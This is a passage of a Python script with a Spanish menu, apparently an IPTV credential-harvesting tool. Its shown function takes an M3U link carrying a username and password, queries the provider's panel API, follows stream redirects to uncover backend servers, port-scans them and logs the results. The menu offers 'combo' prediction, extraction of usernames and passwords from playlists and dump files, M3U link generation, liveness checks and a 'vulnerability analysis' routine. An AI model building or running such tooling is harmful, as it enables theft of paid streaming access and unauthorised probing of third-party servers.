    print(f"{COLOR_YELLOW}Enter the details for M3u URL processing:{COLOR_RESET}")
    url1 = input(f"{COLOR_CYAN}Enter M3u URL: {COLOR_RESET}")

    timeout = float(input(f"{COLOR_CYAN}Enter timeout value (in seconds): {COLOR_RESET}"))
    headers = {
        "User-Agent": "Lavf53.32.100",
        "Accept": "*/*",
        "Icy-MetaData": "1",
    }

    try:
        server1, port1, username, password = extract_info_from_url(url1)
    except Exception as e:
        print(f"{COLOR_RED}Error parsing URL: {e}{COLOR_RESET}")
        return

    new_api_url = (
        f"http://{server1}:{port1}/player_api.php?username={username}&password={password}"
    )

    print(f"\n{COLOR_GREEN}Fetching server information...{COLOR_RESET}")
    try:
        response = requests.get(new_api_url, headers=headers, timeout=timeout)
        response.raise_for_status()

        data = response.json()

        server_info = data.get("server_info", {})
        server_url = server_info.get("url", "default_url")
        server_port = server_info.get("port", "default_port")
        print(f"{COLOR_GREEN}Server URL: {COLOR_YELLOW}{server_url}{COLOR_RESET}")
        print(f"{COLOR_GREEN}Port URL: {COLOR_YELLOW}{server_port}{COLOR_RESET}")

    except requests.exceptions.RequestException as e:
        print(f"{COLOR_RED}Error fetching server info: {e}{COLOR_RESET}")
        server_url = "default_url"
        server_port = "default_port"

    api_url = f"http://{server_url}:{server_port}/player_api.php?action=get_live_streams&username={username}&password={password}"

    redirect_results = []

    print(f"\n{COLOR_GREEN}Fetching stream IDs...{COLOR_RESET}")
    try:
        response = requests.get(api_url, headers=headers, timeout=timeout)
        response.raise_for_status()
        status_code = response.status_code

        try:
            partial_content = response.json()
            if not isinstance(partial_content, list):
                raise ValueError("Expected a list of dictionaries")

            stream_ids = [item["stream_id"] for item in partial_content]
        except (json.JSONDecodeError, ValueError, KeyError) as e:
            print(f"{COLOR_RED}Error parsing JSON: {e}{COLOR_RESET}")
            stream_ids = []

        print(f"{COLOR_GREEN}Status code: {COLOR_YELLOW}{status_code}{COLOR_RESET}")
        print(f"{COLOR_GREEN}Username: {COLOR_YELLOW}{username}{COLOR_RESET}")
        print(f"{COLOR_GREEN}Password: {COLOR_YELLOW}{password}{COLOR_RESET}")
        print(f"{COLOR_GREEN}Number of Stream IDs: {COLOR_YELLOW}{len(stream_ids)}{COLOR_RESET}")
        print("")

        if stream_ids:
            random_stream_ids = random.sample(stream_ids, min(len(stream_ids), 10))
            print(f"{COLOR_GREEN}Random Stream IDs: {COLOR_YELLOW}{random_stream_ids}{COLOR_RESET}")
        else:
            print(f"{COLOR_RED}No stream IDs found.{COLOR_RESET}")
            random_stream_ids = []

    except requests.exceptions.RequestException as e:
        print(f"{COLOR_RED}Error fetching stream IDs: {e}{COLOR_RESET}")
        random_stream_ids = []

    print(f"\n{COLOR_GREEN}Processing stream URLs...{COLOR_RESET}")
    for stream_id in random_stream_ids:
        url = f"http://{server_url}:{server_port}/live/{username}/{password}/{stream_id}.ts"

        try:
            response = requests.get(url, headers=headers, allow_redirects=False)
            status_code = response.status_code

            if status_code == 200:
                print(f"{COLOR_GREEN}Status code 200: {COLOR_YELLOW}Request successful for stream_id {stream_id}.{COLOR_RESET}")
                print(f"{COLOR_GREEN}Final URL: {COLOR_YELLOW}{url}{COLOR_RESET}")
                redirect_results.append((server_url, server_port, status_code))
            elif status_code in [301, 302]:
                print(f"{COLOR_CYAN}Status code {status_code}: {COLOR_YELLOW}Request redirected for stream_id {stream_id}.{COLOR_RESET}")
                redirect_url = response.headers.get("Location")
                if redirect_url:
                    redirect_server, redirect_port, _, _ = extract_info_from_url(redirect_url)
                    redirect_results.append((redirect_server, redirect_port, status_code))
                    print(f"{COLOR_GREEN}Final URL: {COLOR_YELLOW}{redirect_server}:{redirect_port}{COLOR_RESET}")
                else:
                    print(f"{COLOR_RED}Redirect URL not found.{COLOR_RESET}")
            else:
                print(f"{COLOR_RED}Status code {status_code}: Error occurred for stream_id {stream_id}.{COLOR_RESET}")

        except requests.exceptions.RequestException as e:
            print(f"{COLOR_RED}Error making request for stream_id {stream_id}: {e}{COLOR_RESET}")

        time.sleep(timeout)

    unique_results = set(redirect_results)

    ports_to_check = [443, 2052, 8443, 8444, 25462, 25463]  # Add or remove ports if needed
    open_port_results = {}

    print(f"\n{COLOR_GREEN}Checking open ports...{COLOR_RESET}")
    for server, port, _ in unique_results:
        open_ports = [check_port for check_port in ports_to_check if isPortOpen(server, check_port, timeout)]
        if open_ports:
            open_port_results[server] = open_ports

    output_file = os.path.join(combo_folder, 'server_ips_2.txt')

    print(f"\n{COLOR_GREEN}Final Results:{COLOR_RESET}")
    for server, ports in open_port_results.items():
        ports_str = ', '.join(map(str, ports))
        print(f"{COLOR_CYAN}Server: {COLOR_YELLOW}{server}{COLOR_RESET} Ports: {COLOR_YELLOW}{ports_str}{COLOR_RESET}")

    try:
        with open(output_file, 'a', encoding='utf-8') as f:
            if os.path.exists(output_file):
                f.write('\n')
            f.write(f"M3u URL: {url1}\n")
            for server, ports in open_port_results.items():
                ports_str = ', '.join(map(str, ports))
                f.write(f"Server: {server} Ports: {ports_str}\n")
        print(f"{COLOR_GREEN}Results saved to {COLOR_YELLOW}{output_file}{COLOR_RESET}.")
    except IOError as e:
        print(f"{COLOR_RED}Error occurred while writing to file: {e}{COLOR_RESET}")

def main():
    clear_screen()
    
    banner = f"""
    [
    "   ▄████▄   ██░ ██  ▄▄▄       ██▀███   ██▓    ▓██   ██▓",
    "  ▒██▀ ▀█  ▓██░ ██▒▒████▄    ▓██ ▒ ██▒▓██▒     ▒██  ██▒",
    "  ▒▓█    ▄ ▒██▀▀██░▒██  ▀█▄  ▓██ ░▄█ ▒▒██░      ▒██ ██░",
    "  ▒▓▓▄ ▄██▒░▓█ ░██ ░██▄▄▄▄██ ▒██▀▀█▄  ▒██░      ░ ▐██▓░",
    "  ▒ ▓███▀ ░░▓█▒░██▓ ▓█   ▓██▒░██▓ ▒██▒░██████▒  ░ ██▒▓░",
    "  ░ ░▒ ▒  ░ ▒ ░░▒░▒ ▒▒   ▓▒█░░ ▒▓ ░▒▓░░ ▒░▓  ░   ██▒▒▒ ",
    "    ░  ▒    ▒ ░▒░ ░  ▒   ▒▒ ░  ░▒ ░ ▒░░ ░ ▒  ░ ▓██ ░▒░ ",
    "  ░         ░  ░░ ░  ░   ▒     ░░   ░   ░ ░    ▒ ▒ ░░  ",
    "  ░ ░       ░  ░  ░      ░  ░   ░         ░  ░ ░ ░     ",
    "  ░                                              ░ ░   "
]
    """

    print(banner)
    
    while True:
        combo_folder = get_combo_folder_path()
        
        print(f"{COLOR_YELLOW}Seleccione una opción:{COLOR_RESET}")
        print()
        print(f"{COLOR_YELLOW}1.{COLOR_RESET} {COLOR_BLUE}Extraer URLs de Panel desde Enlaces M3u{COLOR_RESET}")
        print(f"{COLOR_YELLOW}2.{COLOR_RESET} {COLOR_BLUE}Extraer URLs M3U desde Archivos{COLOR_RESET}")
        print(f"{COLOR_YELLOW}3.{COLOR_RESET} {COLOR_BLUE}Predecir Tipos de Usuario/Contraseña desde URLs M3u{COLOR_RESET}")
        print(f"{COLOR_YELLOW}4.{COLOR_RESET} {COLOR_BLUE}Generar Enlaces M3u{COLOR_RESET}")
        print(f"{COLOR_YELLOW}5.{COLOR_RESET} {COLOR_BLUE}Extraer Usuario/Contraseña desde Archivos M3U{COLOR_RESET}")
        print(f"{COLOR_YELLOW}6.{COLOR_RESET} {COLOR_BLUE}Verificar Estado Activo de Enlaces M3U{COLOR_RESET}")
        print(f"{COLOR_YELLOW}7.{COLOR_RESET} {COLOR_BLUE}Extraer Usuario/Contraseña desde Archivo de Volcado{COLOR_RESET}")
        print(f"{COLOR_YELLOW}8.{COLOR_RESET} {COLOR_BLUE}Extraer IPs de Volcado 1{COLOR_RESET}")
        print(f"{COLOR_YELLOW}9.{COLOR_RESET} {COLOR_BLUE}Extraer IPs de Volcado 2{COLOR_RESET}")
        print(f"{COLOR_YELLOW}10.{COLOR_RESET} {COLOR_BLUE}Ejecutar Análisis de Vulnerabilidad{COLOR_RESET}")
        print()
        choice = input(f"{COLOR_BLUE_BOLD}Ingrese su elección (1/2/3/4/5/6/7/8/9/10): ")

        if choice == "1":
            extract_base_urls_option()
        elif choice == "2":
            extract_m3u_option()
        elif choice == "3":
            combo_predictor_option()
        elif choice == "4":
            generate_m3u_files()
        elif choice == "5":
            extract_user_pass_from_m3u_playlist_option()
        elif choice == "6":
            check_active_status_option()
        elif choice == "7":
            extract_user_pass_option()
        elif choice == "8":
            print()
            m3ulink = input(f"{COLOR_BLUE_BOLD}Ingrese el enlace M3U: ")
            # ... resto del código para la opción 8 ...
        elif choice == "9":
            option_9()
        elif choice == "10":
            bleed_main()
        else:
            print()
            print(f"{COLOR_RED}Opción inválida. Por favor ingrese una opción válida.{COLOR_RESET}")
        
        print()
        another_option = input(f"{COLOR_GREEN}¿Desea realizar otra operación? (s/n): ")
        if another_option.lower() != 's':
            break

        clear_screen()

main()
